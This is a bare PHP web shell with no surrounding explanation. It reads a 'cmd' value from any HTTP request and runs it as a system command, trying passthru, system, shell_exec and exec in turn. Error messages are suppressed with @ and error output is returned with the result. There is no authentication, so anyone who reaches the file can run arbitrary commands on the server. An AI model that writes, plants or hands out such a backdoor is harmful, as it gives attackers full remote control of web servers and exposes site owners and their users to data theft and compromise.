<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = $_REQUEST['cmd'];
    if(function_exists('passthru')){
        @passthru($cmd." 2>&1");
    } elseif(function_exists('system')){
        @system($cmd." 2>&1");
    } elseif(function_exists('shell_exec')){
        echo @shell_exec($cmd." 2>&1");
    } elseif(function_exists('exec')){
        @exec($cmd." 2>&1", $o);
        echo @implode("\n", $o);
    } else {
        echo "Execution functions are disabled.";
    }
    echo "</pre>";
    die();
}
?>
